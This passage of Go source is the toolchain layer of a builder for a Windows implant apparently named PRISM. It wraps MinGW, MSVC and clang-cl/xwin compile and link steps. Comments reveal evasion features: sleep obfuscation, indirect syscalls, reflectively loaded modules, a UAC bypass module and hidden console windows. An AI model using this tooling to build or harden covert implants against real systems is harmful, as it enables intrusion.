// + lld-link). MinGW remains as an explicit opt-in fallback.
func defaultToolchain() string {
	if runtime.GOOS == "windows" {
		return "msvc"
	}
	return "xwin"
}

// toolchain abstracts the compile + link invocations so the same builder
// code works with both MinGW (gcc) and MSVC (cl.exe + link.exe).
type toolchain interface {
	name() string
	commonFlags() []string                              // flags applied to every compile
	addPrefixFlags(args []string, name string) []string // per-module -DPRISM_MODULE_PREFIX=...
	outputObjFlag(path string) []string                 // -o foo.o (gcc) or /Fo:foo.obj (cl)
	compileOnlyFlag() []string                          // -c (gcc) or /c (cl); flag that puts the compiler in "compile, don't link" mode
	linkFlags(strip, dll bool) []string                 // flags BEFORE sources/objects on the link line
	linkOutFlag(path string) []string                   // e.g. -o foo.exe or /OUT:foo.exe
	systemLibs() []string                               // link-time library list (-lws2_32 or ws2_32.lib)
	objExt() string                                     // .o or .obj
	run(args []string) error                            // invoke the compiler/driver
}

// linkAfterForwarder is an optional capability for toolchains where some
// link flags have to land on the actual linker (post-/link on MSVC) rather
// than the compiler driver. MinGW doesn't need it because gcc accepts
// every link flag directly.
type linkAfterForwarder interface {
	linkAfterForward(strip, dll bool) []string
}

// asmAssembler is an optional capability for toolchains that can assemble
// MASM source (ml64.exe for msvc, llvm-ml64 for xwin). MinGW doesn't
// implement it — those builds fall back to the C syscall stubs.
type asmAssembler interface {
	compileAsm(srcPath, objPath string) error
}

// -----------------------------------------------------------------------
// MinGW / GCC toolchain
// -----------------------------------------------------------------------

type mingwToolchain struct {
	cc string
}

func newMinGW(cc string) toolchain       { return &mingwToolchain{cc: cc} }
func (t *mingwToolchain) name() string   { return "mingw(" + t.cc + ")" }
func (t *mingwToolchain) objExt() string { return ".o" }
func (t *mingwToolchain) commonFlags() []string {
	return []string{
		"-Wall", "-Wextra", "-Wno-unknown-pragmas",
		// _rdrand32_step in sleep_obf.c is an always_inline intrinsic; without
		// -mrdrnd the compiler refuses the inlining.
		"-mrdrnd",
		"-O2",
	}
}
func (t *mingwToolchain) addPrefixFlags(args []string, name string) []string {
	return append(args, "-DPRISM_STATIC", "-DPRISM_MODULE_PREFIX="+name+"_")
}
func (t *mingwToolchain) outputObjFlag(path string) []string {
	return []string{"-o", path}
}
func (t *mingwToolchain) compileOnlyFlag() []string {
	return []string{"-c"}
}
func (t *mingwToolchain) linkFlags(strip, dll bool) []string {
	// GCC's one-shot `gcc -o out src ... -l...` mode: no special flags; the
	// -shared / -s are the only switches we need beyond the default.
	var f []string
	if dll {
		f = append(f, "-shared")
	}
	if strip {
		f = append(f, "-s")
	}
	return f
}
func (t *mingwToolchain) linkOutFlag(path string) []string {
	return []string{"-o", path}
}
func (t *mingwToolchain) systemLibs() []string {
	return []string{
		"-lwinhttp", "-lbcrypt", "-lcrypt32", "-ldnsapi",
		"-lws2_32", "-ladvapi32", "-lshell32", "-liphlpapi", "-lntdll",
		"-luser32", "-ltlhelp32", "-lversion", "-lkernel32", "-lgdi32",
	}
}
func (t *mingwToolchain) run(args []string) error {
	return runCompiler(t.cc, args)
}

// -----------------------------------------------------------------------
// MSVC toolchain (cl.exe + link.exe through vcvars64.bat)
// -----------------------------------------------------------------------
//
// Each cl.exe / link.exe invocation goes through `cmd.exe /c "vcvars64.bat && cl.exe ..."`
// so the env (INCLUDE, LIB, PATH) set by the script is in scope for the
// one-shot call. The script sources VC++'s cl.exe + SDK headers + libs
// into the child cmd.exe, then runs the requested command and exits.

type msvcToolchain struct {
	cc     string // cl.exe
	vcvars string // path to vcvars64.bat
}

func newMSVC(cc, vcvars string) (toolchain, error) {
	if vcvars == "" {
		p, err := findVCVars()
		if err != nil {
			return nil, err
		}
		vcvars = p
	}
	// The builder's --compiler default is the MinGW gcc. If the operator
	// didn't override --compiler (i.e. they're still on the default) we
	// use the vcvars-resolved cl.exe instead. Detect the un-overridden
	// default by value rather than by flag.Present() so the test for
	// "did the user pass --compiler" stays in one place.
	const mingwDefault = "x86_64-w64-mingw32-gcc"
	if cc == "" || cc == mingwDefault {
		cc = "cl.exe" // on PATH once vcvars64.bat runs
	}
	return &msvcToolchain{cc: cc, vcvars: vcvars}, nil
}

func (t *msvcToolchain) name() string   { return "msvc" }
func (t *msvcToolchain) objExt() string { return ".obj" }

func (t *msvcToolchain) commonFlags() []string {
	return []string{
		"/nologo",
		"/W4",
		"/O2",
		"/D", "WIN32",
		"/D", "_WINDOWS",
		"/D", "UNICODE",
		"/D", "_UNICODE",
		"/D", "_CRT_SECURE_NO_WARNINGS",
		"/D", "WIN32_LEAN_AND_MEAN",
		"/D", "_WIN32_WINNT=0x0601",
		// /EHa enables SEH (__try/__except) — required for the module
		// call wrapper in task.c that catches access violations from
		// buggy reflectively-loaded modules so the implant doesn't die.
		"/EHa",
		// Don't pull in the default libcmt name-mangled CRT symbols.
		"/Zl",
	}
}
func (t *msvcToolchain) addPrefixFlags(args []string, name string) []string {
	return append(args, "/D", "PRISM_STATIC", "/D", "PRISM_MODULE_PREFIX="+name+"_")
}
func (t *msvcToolchain) outputObjFlag(path string) []string {
	// /Fo:foo.obj — the colon matters, and /c is required (see
	// compileOnlyFlag) when invoking cl with a /Fo: target.
	return []string{"/Fo:" + path}
}
func (t *msvcToolchain) compileOnlyFlag() []string {
	return []string{"/c"}
}
func (t *msvcToolchain) linkFlags(strip, dll bool) []string {
	// cl.exe-specific flags that belong to the cl driver (not the linker).
	// Link-specific flags go in linkAfterForward() below and are emitted
	// after the /link separator.
	var f []string
	if strip {
		// /DEBUG:NONE is also recognised by cl as a way to drop the PDB,
		// but it actually controls linker debug info — pass it through
		// /link so it lands on the right tool.
	}
	if dll {
		// /LD tells cl.exe to invoke link.exe with /DLL. This is the
		// cl-side equivalent of link's /DLL flag.
		f = append(f, "/LD")
	}
	return f
}

// linkAfterForward returns flags that go AFTER the /link separator and
// therefore land on link.exe (not cl.exe). These are the link-only options
// that cl.exe would otherwise reject as unknown.
func (t *msvcToolchain) linkAfterForward(strip bool, dll bool) []string {
	var f []string
	if strip {
		f = append(f, "/DEBUG:NONE")
	}
	if dll {
		// EXE builds use the console subsystem because the implant entry
		// point is `int main(...)`. The windows subsystem requires a
		// `WinMain` entry which the implant doesn't provide (and switching
		// would mean either a WinMain shim or a #pragma comment linker
		// directive in main.c — we picked the simpler path here).
		//
		// /NOIMPLIB tells link.exe not to emit the import library that
		// /LD would otherwise write alongside the .dll. The modules are
		// loaded reflectively by the implant at runtime — nothing links
		// against them, so the .lib is dead weight and the "Creating
		// library ..." message just clutters the build log.
		f = append(f, "/SUBSYSTEM:WINDOWS", "/MACHINE:X64", "/NOLOGO", "/NOIMPLIB")
	} else {
		// EXE builds run as WINDOWS subsystem (no console window pops
		// up when launched from explorer.exe). main.c provides
		// /ENTRY:mainCRTStartup so link.exe accepts the WINDOWS
		// subsystem against the `int main` entry point — the runtime
		// calls main() as usual, no WinMain shim required.
		f = append(f, "/SUBSYSTEM:WINDOWS", "/MACHINE:X64", "/NOLOGO")
	}
	return f
}
func (t *msvcToolchain) linkOutFlag(path string) []string {
	// cl.exe names the executable with /Fe: (the "F" is capital, the "e"
	// is lowercase, and the colon matters). When invoked through link.exe
	// directly the equivalent flag is /OUT: — but our MSVC driver is cl,
	// so we use /Fe:.
	return []string{"/Fe:" + path}
}
func (t *msvcToolchain) systemLibs() []string {
	// MSVC resolves these by name through the LIB env var that vcvars sets.
	// The .lib extension is implicit for /link's library arguments. The list
	// is the full superset of what the implant + every current module
	// calls into; the linker will drop unreferenced members but the named
	// libraries must be present in LIB so link.exe can find them.
	//
	// Note: tlhelp32.lib no longer exists as a separate library in modern
	// Windows SDKs (Toolhelp32 functions moved into kernel32). Don't list
	// it here or link fails with LNK1181.
	return []string{
		"/link",
		// Core Win32
		"kernel32.lib", "user32.lib", "advapi32.lib", "shell32.lib", "gdi32.lib",
		// Network / DNS / HTTP
		"winhttp.lib", "ws2_32.lib", "dnsapi.lib", "iphlpapi.lib",
		// Crypto / certs
		"bcrypt.lib", "crypt32.lib",
		// NT natives
		"ntdll.lib",
		// COM (used by uac_cmstplua's CoInitializeEx / CoGetObject)
		"ole32.lib",
		// Static CRT trio — compiled into the EXE, no VCRUNTIME140/UCRT DLL
		// imports. Real __C_specific_handler (SEH), __chkstk, security cookie,
		// _snprintf, etc. CRT-free in the sense of "no CRT DLL imports."
		"libcmt.lib", "libvcruntime.lib", "libucrt.lib",
		// Used by GetVersionExA in sysinfo
		"version.lib",
	}
}
func (t *msvcToolchain) run(args []string) error {
	return t.runTool(t.cc, args)
}

// compileAsm invokes ml64.exe (MASM) to assemble a .asm file. ml64 is
// on PATH after vcvars64.bat runs alongside cl.exe. Used for the
// indirect-syscall stub (core/syscall_stub.asm) which MSVC x64 can't
// express via inline asm.
func (t *msvcToolchain) compileAsm(srcPath, objPath string) error {
	// MASM's /Fo expects a space-separated path, not cl.exe's "/Fo:path"
	// colon syntax — `/Fo:C:\foo` produces "cannot open file : :C:\foo".
	return t.runTool("ml64.exe", []string{"/c", "/nologo", "/Fo", objPath, srcPath})
}

// runTool writes a small .bat file that does `call vcvars64.bat && <tool> <args>`
// and execs it. Shared by run() (which passes t.cc) and compileAsm()
// (which passes "ml64.exe"). Trying to build that command line as a
// single cmd.exe /c string fights cmd's own argument parser (it doesn't
// process `\"` like a shell would). A .bat file is the most reliable way
// to pass the right env to the child process.
func (t *msvcToolchain) runTool(tool string, args []string) error {
	bat, err := os.CreateTemp("", "prism-msvc-*.bat")
	if err != nil {
		return err
	}
	defer os.Remove(bat.Name())

	var b strings.Builder
	b.WriteString("@echo off\r\n")
	b.WriteString("call \"")
	b.WriteString(t.vcvars)
	b.WriteString("\" >nul\r\n")
	b.WriteString("\"")
	b.WriteString(tool)
	b.WriteString("\"")
	for _, a := range args {
		// Wrap every arg in quotes — cl.exe / ml64.exe flags never
		// contain unquoted special characters that need shell-escaping
		// beyond the standard "double up embedded quotes" pattern
		// (we never have those).
		b.WriteString(" \"")
		b.WriteString(a)
		b.WriteString("\"")
	}
	b.WriteString("\r\n")
	if _, err := bat.WriteString(b.String()); err != nil {
		bat.Close()
		return err
	}
	bat.Close()

	cmd := exec.Command("cmd.exe", "/c", bat.Name())
	cmd.Stdout = os.Stdout
	cmd.Stderr = os.Stderr
	return cmd.Run()
}

// findVCVars searches the standard Visual Studio Build Tools / Community
// install paths for vcvars64.bat. Returns the first match.
func findVCVars() (string, error) {
	candidates := []string{
		// VS 2022 / 2026 Build Tools (x64 native toolchain)
		`C:\Program Files (x86)\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat`,
		`C:\Program Files\Microsoft Visual Studio\2022\BuildTools\VC\Auxiliary\Build\vcvars64.bat`,
		`C:\Program Files (x86)\Microsoft Visual Studio\2022\Community\VC\Auxiliary\Build\vcvars64.bat`,
		`C:\Program Files\Microsoft Visual Studio\2022\Community\VC\Auxiliary\Build\vcvars64.bat`,
		// "18" / "19" (newer side-by-side install ids)
		`C:\Program Files (x86)\Microsoft Visual Studio\18\BuildTools\VC\Auxiliary\Build\vcvars64.bat`,
		`C:\Program Files\Microsoft Visual Studio\18\BuildTools\VC\Auxiliary\Build\vcvars64.bat`,
		`C:\Program Files (x86)\Microsoft Visual Studio\19\BuildTools\VC\Auxiliary\Build\vcvars64.bat`,
	}
	for _, p := range candidates {
		if _, err := os.Stat(p); err == nil {
			return p, nil
		}
	}
	return "", errors.New("vcvars64.bat not found in standard VS install paths; pass --vcvars")
}

// -----------------------------------------------------------------------
// xwin toolchain (clang-cl + llvm-ml64 + lld-link against an xwin splat)
// -----------------------------------------------------------------------
//
// Cross-compiles MSVC-compatible Windows binaries from macOS/Linux with no
// Visual Studio install. The "splat" (https://github.com/Jake-Andrew/xwin)
// supplies the CRT + Windows SDK headers/libs; clang-cl is the cl.exe
// driver and lld-link is link.exe. Flag shape mirrors msvcToolchain — the
// differences are the -imsvc include dirs (system-header semantics, no
// vcvars env), the pinned target triple, and running the tools directly.
//
// x64-only: --target=x86_64-pc-windows-msvc is hardcoded because the
// standard splat ships crt/lib/x86_64 and sdk/lib/{um,ucrt}/x86_64 only.

type xwinToolchain struct {
	cc      string // clang-cl (driver)
	ml      string // llvm-ml64 (MASM assembler)
	xwinDir string // splat root, contains crt/ and sdk/
}

func newXwin(cc, xwinDir string) (toolchain, error) {
	// clang-cl: explicit --compiler wins; else PATH; else the standard
	// Homebrew LLVM prefixes (the common cross-compile setup on macOS).
	const mingwDefault = "x86_64-w64-mingw32-gcc"
	if cc == "" || cc == mingwDefault {
		cc = ""
		for _, c := range []string{
			"clang-cl",
			"/opt/homebrew/opt/llvm/bin/clang-cl",
			"/usr/local/opt/llvm/bin/clang-cl",
			"/usr/local/bin/clang-cl",
		} {
			if _, err := exec.LookPath(c); err == nil {
				cc = c
				break
			}
		}
		if cc == "" {
			return nil, errors.New("xwin: clang-cl not found (install LLVM: brew install llvm); pass --compiler /path/to/clang-cl")
		}
	}

	// llvm-ml64 assembles syscall_stub.asm; accept the llvm-ml alias and
	// the LLVM prefix that clang-cl came from.
	ml := ""
	for _, c := range []string{"llvm-ml64", "llvm-ml"} {
		if _, err := exec.LookPath(c); err == nil {
			ml = c
			break
		}
	}
	if ml == "" {
		dir := filepath.Dir(cc)
		for _, c := range []string{
			filepath.Join(dir, "llvm-ml64"),
			filepath.Join(dir, "llvm-ml"),
		} {
			if _, err := os.Stat(c); err == nil {
				ml = c
				break
			}
		}
	}
	if ml == "" {
		return nil, errors.New("xwin: llvm-ml64 not found (ships with LLVM); cannot assemble syscall_stub.asm")
	}

	// lld-link must be resolvable via PATH: clang-cl selects the linker by
	// NAME (-fuse-ld=lld -> "lld-link") on non-Windows hosts and spawns it
	// from PATH. The absolute-path form is unusable — the driver mangles it
	// into "<triple>-coff-<path>" and posix_spawn fails.
	if _, err := exec.LookPath("lld-link"); err != nil {
		return nil, errors.New("xwin: lld-link not found on PATH (brew install lld, or brew install llvm); clang-cl cannot link without it")
	}

	// Splat resolution: --xwin-dir > $XWIN_HOME > ~/xwin-out > repo-local
	// .xwin (walk up from the working dir — build.sh runs from the repo
	// root, so it finds <prism>/.xwin without any extra config).
	if xwinDir == "" {
		xwinDir = os.Getenv("XWIN_HOME")
	}
	if xwinDir == "" {
		if home, err := os.UserHomeDir(); err == nil && home != "" {
			p := filepath.Join(home, "xwin-out")
			if splatOK(p) {
				xwinDir = p
			}
		}
	}
	if xwinDir == "" {
		if wd, err := os.Getwd(); err == nil {
			for d := wd; ; d = filepath.Dir(d) {
				if splatOK(filepath.Join(d, ".xwin")) {
					xwinDir = filepath.Join(d, ".xwin")
					break
				}
				if d == filepath.Dir(d) { // reached the fs root
					break
				}
			}
		}
	}
	if xwinDir == "" {
		return nil, errors.New("xwin: no splat found; pass --xwin-dir <splat> or set XWIN_HOME (see https://github.com/Jake-Andrew/xwin)")
	}
	if !splatOK(xwinDir) {
		return nil, fmt.Errorf("xwin: %s is not a splat (missing crt/lib or sdk/lib)", xwinDir)
	}

	return &xwinToolchain{cc: cc, ml: ml, xwinDir: xwinDir}, nil
}

// splatOK reports whether dir looks like an xwin splat root (crt/ + sdk/).
func splatOK(dir string) bool {
	if dir == "" {
		return false
	}
	_, err1 := os.Stat(filepath.Join(dir, "crt", "lib"))
	_, err2 := os.Stat(filepath.Join(dir, "sdk", "lib"))
	return err1 == nil && err2 == nil
}

func (t *xwinToolchain) name() string   { return "xwin" }
func (t *xwinToolchain) objExt() string { return ".obj" }
func (t *xwinToolchain) commonFlags() []string {
	f := []string{
		"/nologo",
		"/W4",
		"/O2",
		"/D", "WIN32",
		"/D", "_WINDOWS",
		"/D", "UNICODE",
		"/D", "_UNICODE",
		"/D", "_CRT_SECURE_NO_WARNINGS",
		"/D", "WIN32_LEAN_AND_MEAN",
		"/D", "_WIN32_WINNT=0x0601",
		// /EHa enables SEH (__try/__except) — required for the module
		// call wrapper in task.c (same rationale as the msvc toolchain).
		"/EHa",
		// Don't pull in default CRT libs; the link step names them
		// explicitly (libcmt/libvcruntime/libucrt).
		"/Zl",
		// Host clang-cl (e.g. arm64 macOS) defaults to a host-arch
		// Windows target; pin the x64 triple. The splat is x64-only.
		"--target=x86_64-pc-windows-msvc",
		// sleep_obf.c calls _rdrand32_step unconditionally; clang gates
		// that intrinsic behind the rdrnd feature (same flag the mingw
		// toolchain passes via -mrdrnd).
		"-mrdrnd",
		// On non-Windows hosts clang-cl's default linker is "link.exe"
		// (it looks for a Visual Studio install); force lld-link. Name
		// form only — the driver mangles an absolute path.
		"-fuse-ld=lld",
	}
	// -imsvc (not /I) so clang-cl treats SDK/CRT headers as system
	// headers — suppresses warnings from Microsoft's own code, matching
	// how a vcvars-configured cl.exe sees them.
	for _, sub := range []string{
		filepath.Join(t.xwinDir, "crt", "include"),
		filepath.Join(t.xwinDir, "sdk", "include", "ucrt"),
		filepath.Join(t.xwinDir, "sdk", "include", "um"),
		filepath.Join(t.xwinDir, "sdk", "include", "shared"),
		filepath.Join(t.xwinDir, "sdk", "include", "winrt"),
	} {
		if _, err := os.Stat(sub); err == nil {
			f = append(f, "-imsvc", sub)
		}
	}
	return f
}
func (t *xwinToolchain) addPrefixFlags(args []string, name string) []string {
	return append(args, "/D", "PRISM_STATIC", "/D", "PRISM_MODULE_PREFIX="+name+"_")
}
func (t *xwinToolchain) outputObjFlag(path string) []string {
	return []string{"/Fo:" + path}
}
func (t *xwinToolchain) compileOnlyFlag() []string {
	return []string{"/c"}
}
func (t *xwinToolchain) linkFlags(strip, dll bool) []string {
	var f []string
	if dll {
		// /LD: clang-cl drives lld-link with /DLL — the same one-shot
		// compile-then-link shape as cl.exe.
		f = append(f, "/LD")
	}
	// Driver-side linker selection (must precede the /link separator in
	// systemLibs): on non-Windows hosts clang-cl defaults to "link.exe".
	// Also present in commonFlags for one-shot compiles; harmless twice.
	f = append(f, "-fuse-ld=lld")
	// Pin the target triple on the link phase too (commonFlags covers the
	// compile phase). Without it the driver derives defaults from the HOST
	// triple (e.g. arm64-pc-windows-msvc -> bogus -libpath:lib/arm64).
	f = append(f, "--target=x86_64-pc-windows-msvc")
	return f
}
func (t *xwinToolchain) linkOutFlag(path string) []string {
	return []string{"/Fe:" + path}
}
func (t *xwinToolchain) systemLibs() []string {
	// Everything after /link is forwarded to lld-link, mirroring how
	// cl.exe forwards to link.exe. /libpath: entries must precede the
	// library names they resolve. Same lib set as the msvc toolchain
	// (static CRT trio, no tlhelp32.lib).
	return []string{
		"/link",
		"/libpath:" + filepath.Join(t.xwinDir, "crt", "lib", "x86_64"),
		"/libpath:" + filepath.Join(t.xwinDir, "sdk", "lib", "ucrt", "x86_64"),
		"/libpath:" + filepath.Join(t.xwinDir, "sdk", "lib", "um", "x86_64"),
		"kernel32.lib", "user32.lib", "advapi32.lib", "shell32.lib", "gdi32.lib",
		"winhttp.lib", "ws2_32.lib", "dnsapi.lib", "iphlpapi.lib",
		"bcrypt.lib", "crypt32.lib",
		"ntdll.lib",
		"ole32.lib",
		"libcmt.lib", "libvcruntime.lib", "libucrt.lib",
		"version.lib",
	}
}

// linkAfterForward returns flags that go AFTER the /link separator and
// therefore land on lld-link. lld-link accepts the same switches as
// link.exe, so this is byte-identical to the msvc toolchain's set.
func (t *xwinToolchain) linkAfterForward(strip bool, dll bool) []string {
	var f []string
	if strip {
		f = append(f, "/DEBUG:NONE")
	}
	if dll {
		f = append(f, "/SUBSYSTEM:WINDOWS", "/MACHINE:X64", "/NOLOGO", "/NOIMPLIB")
	} else {
		f = append(f, "/SUBSYSTEM:WINDOWS", "/MACHINE:X64", "/NOLOGO")
	}
	return f
}
func (t *xwinToolchain) run(args []string) error {
	// clang-cl is a native host binary — no cmd.exe/vcvars wrapper needed.
	// Input file paths are rewritten relative to the working directory:
	// clang-cl treats any free-standing argument starting with '/' as an
	// option, so absolute POSIX paths (sources, objects) would be parsed
	// as flags (e.g. '/Users/...' -> '/U'). Relative paths are ambiguous
	// nowhere. Option values (-imsvc, /libpath:, /Fo:, /Fe:) are consumed
	// as values, not parsed as options, so they stay absolute.
	rewritten := make([]string, len(args))
	for i, a := range args {
		rewritten[i] = t.inputPath(a)
	}
	return runCompiler(t.cc, rewritten)
}

// inputPath rewrites a leading-'/' arg to a relative path when it names an
// existing regular file (source or object). Directories and option tokens
// are left untouched: they are option values (-imsvc, /libpath:, /Fo:,
// /Fe:) or non-file tokens, neither of which clang-cl misparses.
//
// The base for Rel must be the CWD path, not "." — filepath.Rel treats "."
// as a different volume than an absolute Unix path and fails.
func (t *xwinToolchain) inputPath(a string) string {
	if !strings.HasPrefix(a, "/") {
		return a
	}
	fi, err := os.Stat(a)
	if err != nil || !fi.Mode().IsRegular() {
		return a
	}
	wd, err := os.Getwd()
	if err != nil {
		return a
	}
	if rel, err := filepath.Rel(wd, a); err == nil {
		return rel
	}
	return a
}

// compileAsm invokes llvm-ml64, the MASM-compatible assembler shipped
// with LLVM. Same /Fo space-separated form as ml64.exe. The obj path is
// relativized unconditionally — it doesn't exist yet when the assembler
// runs, so the existence check in inputPath would leave it absolute.
func (t *xwinToolchain) compileAsm(srcPath, objPath string) error {
	relObj := objPath
	if strings.HasPrefix(objPath, "/") {
		if wd, err := os.Getwd(); err == nil {
			if rel, err := filepath.Rel(wd, objPath); err == nil {
				relObj = rel
			}
		}
	}
	return runCompiler(t.ml, []string{"/c", "/nologo", "/Fo", relObj, t.inputPath(srcPath)})
}

func newToolchain(name, cc, vcvars, xwinDir string) (toolchain, error) {
	switch strings.ToLower(name) {
	case "", "mingw", "gcc":
		return newMinGW(cc), nil
	case "msvc", "cl":
		return newMSVC(cc, vcvars)
	case "xwin", "clang-cl", "clangcl":
		return newXwin(cc, xwinDir)
	default:
		return nil, fmt.Errorf("unknown --toolchain %q (want mingw, msvc, or xwin)", name)
	}
}

func splitCSV(s string) []string {
	if strings.TrimSpace(s) == "" {
		return nil
	}
	parts := strings.Split(s, ",")
	var out []string
	for _, p := range parts {
		p = strings.TrimSpace(p)
		if p == "" {
			continue
		}
		out = append(out, p)
	}
	return out
}

func contains(list []string, v string) bool {
	for _, x := range list {
		if x == v {
			return true
		}
	}
	return false
}

func fatal(format string, args ...interface{}) {
	fmt.Fprintf(os.Stderr, "[!] "+format+"\n", args...)
	os.Exit(1)
}
